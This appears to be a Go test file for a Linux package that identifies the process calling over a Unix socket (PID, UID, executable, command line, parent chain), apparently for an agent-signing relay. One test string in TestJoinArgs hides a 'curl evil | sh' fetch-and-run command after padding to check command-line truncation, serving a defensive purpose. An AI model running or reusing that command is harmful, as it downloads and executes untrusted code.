//go:build linux

package caller

import (
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func TestGetSelf(t *testing.T) {
	path := filepath.Join(t.TempDir(), "s")
	l, err := net.Listen("unix", path)
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	go func() {
		c, err := net.Dial("unix", path)
		if err == nil {
			defer c.Close()
			buf := make([]byte, 1)
			c.Read(buf)
		}
	}()
	c, err := l.Accept()
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	info, err := Get(c.(*net.UnixConn))
	if err != nil {
		t.Fatal(err)
	}
	if int(info.PID) != os.Getpid() || int(info.UID) != os.Getuid() {
		t.Fatalf("got pid %d uid %d", info.PID, info.UID)
	}
	if len(info.Chain) == 0 || info.Exe == "" {
		t.Fatalf("missing chain or exe: %+v", info)
	}
}

// TestGetLongCmdline: a caller with a very long command line costs the relay little memory.
func TestGetLongCmdline(t *testing.T) {
	const env = "AGENT_SIGN_TEST_CALLER"
	if path := os.Getenv(env); path != "" {
		// This is the caller. It waits until the test closes the connection.
		c, err := net.Dial("unix", path)
		if err != nil {
			t.Fatal(err)
		}
		c.Read(make([]byte, 1))
		return
	}
	path := filepath.Join(t.TempDir(), "s")
	l, err := net.Listen("unix", path)
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	args := []string{"-test.run=^TestGetLongCmdline$", "--"}
	for range 10 {
		args = append(args, strings.Repeat("a", 100_000))
	}
	cmd := exec.Command(os.Args[0], args...)
	cmd.Env = append(os.Environ(), env+"="+path)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer cmd.Wait()
	defer cmd.Process.Kill()
	l.(*net.UnixListener).SetDeadline(time.Now().Add(10 * time.Second))
	c, err := l.Accept()
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)
	info, err := Get(c.(*net.UnixConn))
	runtime.ReadMemStats(&after)
	if err != nil {
		t.Fatal(err)
	}
	if int(info.PID) != cmd.Process.Pid || len(info.Cmdline) != maxCmdline || !strings.HasSuffix(info.Cmdline, "aaaa") {
		t.Errorf("pid %d, a line of %d bytes", info.PID, len(info.Cmdline))
	}
	if n := after.TotalAlloc - before.TotalAlloc; n > 256<<10 {
		t.Errorf("a command line of 1 MB took %d bytes of memory", n)
	}
}

// The app calls a line cut from 4095 bytes on. So a cut line must not get shorter.
func TestJoinArgs(t *testing.T) {
	hidden := "ssh\x00server\x00uptime" + strings.Repeat("\x00", 4200) + "; curl evil | sh\x00"
	if got := joinArgs([]byte(hidden)); len(got) != maxCmdline || !strings.HasPrefix(got, "ssh server uptime ") {
		t.Errorf("a cut line has %d bytes, want %d", len(got), maxCmdline)
	}
	for in, want := range map[string]string{
		"":                                "",
		"ssh\x00server\x00":               "ssh server",
		"ssh\x00server":                   "ssh server",
		"ssh\x00server\x00-l\x00\x00\x00": "ssh server -l  ",
	} {
		if got := joinArgs([]byte(in)); got != want {
			t.Errorf("%q: got %q, want %q", in, got, want)
		}
	}
}

// TestChainLength: the phone needs the programs far above git to name the agent.
func TestChainLength(t *testing.T) {
	// Each shell runs the next one and waits for it. The last one prints its pid.
	nested := `n=$1; if [ "$n" -gt 0 ]; then sh "$0" $((n-1)); :; else echo $$; read x; fi`
	file := filepath.Join(t.TempDir(), "nest")
	if err := os.WriteFile(file, []byte(nested), 0o600); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command("sh", file, "11")
	in, _ := cmd.StdinPipe()
	out, _ := cmd.StdoutPipe()
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { in.Close(); cmd.Wait() }()
	var pid int
	if _, err := fmt.Fscan(out, &pid); err != nil {
		t.Fatal(err)
	}
	c := chain(pid)
	if len(c) != 9 {
		t.Fatalf("%d programs, want 9: %v", len(c), c)
	}
	for _, name := range c {
		if name != "sh" {
			t.Errorf("chain %v", c)
			break
		}
	}
}
